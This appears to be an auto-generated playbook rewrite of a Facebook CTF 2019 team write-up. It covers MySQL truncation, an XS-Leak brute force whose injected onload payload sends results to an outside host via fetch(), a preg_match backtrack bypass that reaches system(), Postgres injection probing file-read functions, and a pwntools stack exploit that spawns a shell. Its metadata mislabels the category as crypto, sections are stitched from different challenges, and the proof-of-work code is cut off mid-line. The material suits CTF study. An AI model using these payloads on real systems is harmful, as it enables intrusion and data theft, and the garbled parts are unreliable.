# Facebook CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D7DBCD575AE16564`
> Repository: balsn/ctf_writeup
> Original path: 20190603-facebookctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190603-facebookctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 20190603 Facebookctf
**Difficulty:** 

## Description

We're given the php source code: add.php, db.php, footer.php, header.php, index.php, view.php. And there are some simple MySQL instructions in it, but all sql statements prepared well. In the db.php, it shows us the table structure: We should login as facebook to get the flag in the database. But we can't SQL Injection and we don't have the password of the user facebook. Since that data type of name column in the table products is char(64), so maybe we can try MySQL Truncation vulnerability to insert a different facebook user. In non-strict mode, if we insert a very long value to varchar or char, it will cause the result to be truncated. (In August 2008, Stefan Esser put forward the SQL colu

## Concept

This challenge looks same as 35C3 CTF filemanager: Register / Login / Logout Add note Search Note Report bug Let's try to report my domain and view the request: HeadlessChrome/74.0.3729.169 Safari/537.36 Chrome 74, it seems like we can't use XSS Auditor to leak data. Because it goes back to filter mode from block mode. After fuzzing, we found two special characters: _ will match any single character % will match many characters we can use this feature to get the length of the flag In Search note, if it found any note, it will use iframe to import the corresponding note to the page.

## Objective

Reproduce the documented solution for Facebook CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Product Manager
- Exploit
- Exploit (command 2)
- rceservice

## Tools

python, pwntools, file, radare2

## Phases

### analysis: Product Manager

We're given the php source code: add.php, db.php, footer.php, header.php, index.php, view.php. And there are some simple MySQL instructions in it, but all sql statements prepared well. In the db.php, it shows us the table structure: We should login as facebook to get the flag in the database. But we can't SQL Injection and we don't have the password of the user facebook. Since that data type of name column in the table products is char(64), so maybe we can try MySQL Truncation vulnerability to i

Documented artifact:
CREATE TABLE products (
  name char(64),
  secret char(64),
  description varchar(250)
);

INSERT INTO products VALUES('facebook', sha256(....), 'FLAG_HERE');
INSERT INTO products VALUES('messenger', sha256(....), ....);
INSERT INTO products VALUES('instagram', sha256(....), ....);
INSERT INTO products VALUES('whatsapp', sha256(....), ....);
INSERT INTO products VALUES('oculus-rift', sha256(....), ....);

**Expected:** shows us the table structure: We should login as facebook to get the flag in the database.

### exploitation: Exploit

Obviously, this is a XS-Leak challenge We can use frame count (contentWindow.length) to identify whether it found the notes or not found => frame count >= 1 not found => frame count = 0 Write a script to bruteforce it: And the log.php in above script is: If we found the character, then we will receive the ok request message. Then we can try the next character. flag: <REDACTED_FLAG>

```python
import requests
import hashlib
import re

def POW(target):
    mx = 10 ** 8
    nonce = 0
    while nonce ABCDEFGHIJKLMNOPQRSTUVWXYZ_"

for i in alphabet:

    cookie = {"session":"286b4d92-cf9d-5d8e-9da2-0d2ce4617ac3", "session":".eJwljgkOwzAMBP_C5oUOkiL2mUA8hKS14ySI32Mg2HJmgPBAYx15PmF_H5du8HgF7CdqXaVwJOG4qj0saBWt6qUPGegmprfD5u6JVKVRXblWbZ74PI16Yl9cR5_CLDciTxJyq3fVE9uMKbpKM13JEpjC3tpAD0jgOvP4n8HW4PsDAIIvzQ.XPJRVA.xJ6roM-pNGsVmS9dS0rJr_BoCpI;"}

    r = requests.get("http://challenges.fbctf.com:8082/report_bugs", cookies=cookie)

    x = re.findall("proof of work for (.*) \(", r.text)
    print(x[0])

    ans = POW(x[0])
    print "ans:" + ans

    r2 = requests.post("http://challenges.fbctf.com:8082/report_bugs", data={"link":"http://kaibro.tw/log.php?1="+i, "pow_sol":ans, "body":"","title":""}, cookies=r.cookies)
    print r2.text
```

### exploitation: Exploit (command 2)

Obviously, this is a XS-Leak challenge We can use frame count (contentWindow.length) to identify whether it found the notes or not found => frame count >= 1 not found => frame count = 0 Write a script to bruteforce it: And the log.php in above script is: If we found the character, then we will receive the ok request message. Then we can try the next character. flag: <REDACTED_FLAG>

```php
%}" onload="if(this.contentWindow.length>=1){fetch('http://kaibro.tw/?fb=ok');}">
```

### exploitation: rceservice

This challenge is very short: It uses preg_match() to block a lot of patterns. But we know that PHP has pcre.backtrack_limit, and the value of it is 1000000 by default. When the regex matching backtrack more than 1000000 times, the preg_match will return false directly. (Detail: https://www.php.net/manual/en/pcre.configuration.php) (regex101 is your good friend) You can test this special feature on your php console: So if the number of backtracking times exceeds the limit, the preg_match will re

```php
';
  } elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
    echo 'Hacking attempt detected';
  } else {
    echo 'Attempting to run command:';
    $cmd = json_decode($json, true)['cmd'];
    if ($cmd !== NULL) {
      system($cmd);
    } else {
      echo 'Invalid input';
    }
    echo '';
  }
}

?>
```

**Expected:** drwxr-xr-x 1 root root       4096 May 26 21:20 ..
-r--r--r-- 1 root rceservice   43 May 23 03:58 flag
dr-xr-xr-x 1 root rceservice 4096 May 26 21:20 jail

### exploitation: rceservice (command 2)

This challenge is very short: It uses preg_match() to block a lot of patterns. But we know that PHP has pcre.backtrack_limit, and the value of it is 1000000 by default. When the regex matching backtrack more than 1000000 times, the preg_match will return false directly. (Detail: https://www.php.net/manual/en/pcre.configuration.php) (regex101 is your good friend) You can test this special feature on your php console: So if the number of backtracking times exceeds the limit, the preg_match will re

Documented artifact:
php > var_dump(preg_match("/union.+select/is", "union select /*".str_repeat("s", 1000000)));
bool(false)
php > var_dump(preg_match("/union.+select/is", "union select /*".str_repeat("s", 1)));
int(1)

**Expected:** drwxr-xr-x 1 root root       4096 May 26 21:20 ..
-r--r--r-- 1 root rceservice   43 May 23 03:58 flag
dr-xr-xr-x 1 root rceservice 4096 May 26 21:20 jail

### exploitation: rceservice (command 3)

This challenge is very short: It uses preg_match() to block a lot of patterns. But we know that PHP has pcre.backtrack_limit, and the value of it is 1000000 by default. When the regex matching backtrack more than 1000000 times, the preg_match will return false directly. (Detail: https://www.php.net/manual/en/pcre.configuration.php) (regex101 is your good friend) You can test this special feature on your php console: So if the number of backtracking times exceeds the limit, the preg_match will re

```python
import requests

payload = '{"cmd":"ls /","zz":"' + "a"*(1000000) + '"}'

r = requests.post("http://challenges.fbctf.com:8085/", data={"cmd":payload})
print r.text
```

**Expected:** drwxr-xr-x 1 root root       4096 May 26 21:20 ..
-r--r--r-- 1 root rceservice   43 May 23 03:58 flag
dr-xr-xr-x 1 root rceservice 4096 May 26 21:20 jail

### analysis: events

This challenge has some basic functions: register/login, added events(Name or Address), Admin Panel. Our goal is to login as admin to view the admin panel. In the beginning, we tried to decrypt the user cookie. The cookie consists of three parts: data, timestamp, signature. e.g. Inp4YyI.XPZfEQ.Mr7NJDYuYIF6sf87wTcKCYuBBVc. We can use the following script to decrypt data and timestamp: But we don't have any secret key, so we can't sign the cookie. Then I found that someone use username:asd and pas

```python
from itsdangerous import base64_decode

s = "ImFzZCI.XPVouA.bToZpDkYXf5CMWcolC-CWgdaDdU"
data, timestamp,secret = <REDACTED_SECRET>'.')

print(base64_decode(data))
print(int.from_bytes(base64_decode(timestamp),byteorder='big'))
```

**Expected:** show': 'dict', 'name': 'a', 'owner_id': 67, 'address': 'a', 'id': 5335} OK.

### analysis: hr_admin_module

This challenge tells us that there are some secrets in the /var/lib/postgresql/data/secret, but the current user doesn't have sufficient permissions to access it. (This path tells us that backend DBMS is postgresql.) There is a weird disabled function Search users, but we can still send the request with the parameter user_search. If my input is invalid SQL statement, it will show the warning message on the next request. e.g. warning: admin', ''', 'kaibro_30_cm, ... no warning: admin'--, '', '||'

Documented artifact:
version: (Debian 11.2-1.pgdg90+1)
current_db: docker_db
current_schema: public
table of public: searches
columns of searches: id,search
current_query: SELECT * FROM searches WHERE search = 'YOUR_INPUT'

**Expected:** show the warning message on the next request.

### analysis: hr_admin_module (command 2)

This challenge tells us that there are some secrets in the /var/lib/postgresql/data/secret, but the current user doesn't have sufficient permissions to access it. (This path tells us that backend DBMS is postgresql.) There is a weird disabled function Search users, but we can still send the request with the parameter user_search. If my input is invalid SQL statement, it will show the warning message on the next request. e.g. warning: admin', ''', 'kaibro_30_cm, ... no warning: admin'--, '', '||'

Documented artifact:
pg_stat_get_db_temp_files
 pg_walfile_name_offset
 pg_walfile_name
 pg_rotate_logfile_old
 pg_read_file_old
 pg_read_file
 pg_read_binary_file
 pg_stat_file
 pg_relation_filenode
 pg_filenode_relation
 pg_relation_filepath
 pg_show_all_file_settings
 pg_hba_file_rules
 pg_rotate_logfile
 pg_current_logfile

**Expected:** show the warning message on the next request.

### analysis: hr_admin_module (command 3)

This challenge tells us that there are some secrets in the /var/lib/postgresql/data/secret, but the current user doesn't have sufficient permissions to access it. (This path tells us that backend DBMS is postgresql.) There is a weird disabled function Search users, but we can still send the request with the parameter user_search. If my input is invalid SQL statement, it will show the warning message on the next request. e.g. warning: admin', ''', 'kaibro_30_cm, ... no warning: admin'--, '', '||'

Documented artifact:
loread
 pg_stat_get_db_blk_read_time
 pg_read_file_old
 pg_read_file
 pg_read_binary_file

**Expected:** show the warning message on the next request.

### analysis: nomoreseacrypt

Given a C++, static linked binary ( stripped ) and an encrypted file temp.bin, we were asked to recover the encrypted data. After spending some time reversing the binary, we figured out that: The username of the euid has to be "buildmaster" It will open a file "/home/buildmaster/src/charmony/lib/strangefinder/splinesreticulator.cpp", encrypt it and write it to temp.bin. The first line of the file should be "// Copyright 2019 - QwarkSoft" It will use the following pseudo code to encrypt the file:

```c
srandom(time(NULL));
set_random_string(rand_string, 32LL); // generate random string with random()
init_initbuf(initbuf); // initbuf's content is fixed
set_buf4(buf4, rand_string, xmmword_7BE140, initbuf); // write to buf4
encrypt(buf4, file_content, file_sz, initbuf); // write to file_content
```

### analysis: otp_server

The return value of snprintf(target, "%0x100s", src) is the size of the source string which we want to copy. Thus, we can simply leak the other values on the stack. e.g. libc, canary, etc. Due to we can also leak the nonce read from /dev/urandom, we are able to write arbitrary bytes on the stack, trigger one_gadget and get shell. Exploit:

```python
from pwn import *

#r = process('./otp_server')
r = remote('challenges3.fbctf.com', 1338)

def set_key(ctx):
    r.sendafter('>>>', '1')
    r.sendafter(':', ctx)

def encrypt(ctx):
    r.sendafter('>>>', '2')
    r.sendafter(':', ctx)

def get_nounce(gadget):
    for i in range(4, 7):
        print(i)
        while True:
            set_key('A'*0x11 + ('A'*(6-i)) + "\x00")
            encrypt('A'*0x100)
            r.recvline()
            r.recvline()
            r.recvn(0x108)
            r.recvn(9)
            r.recvn((8+(2-i)))
            nouce = u32(r.recvn(4))
            nouce = (nouce >> 24 ) & 0xff
            print('nouce', hex(nouce))
            if (nouce == (gadget>>(((6-i)*8)))&0xff):
                break

set_key('A'*0x30)
encrypt('A'*0x100)
r.recvline()
r.recvline()
r.recvn(0x108)
canary = u64(r.recvn(8))
base = u64(r.recvn(8)) - 0xdd0
libc = u64(r.recvn(8)) - 0x21b97

gadget = libc+0x4f322

print('gadget', hex(gadget))
print('canary', hex(canary))
print('base', hex(base))
print('libc', hex(libc))

get_nounce(gadget);

r.interactive()
```

**Expected:** return value of snprintf(target, "%0x100s", src) is the size of the source string which we want to copy.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190603-facebookctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190603-facebookctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
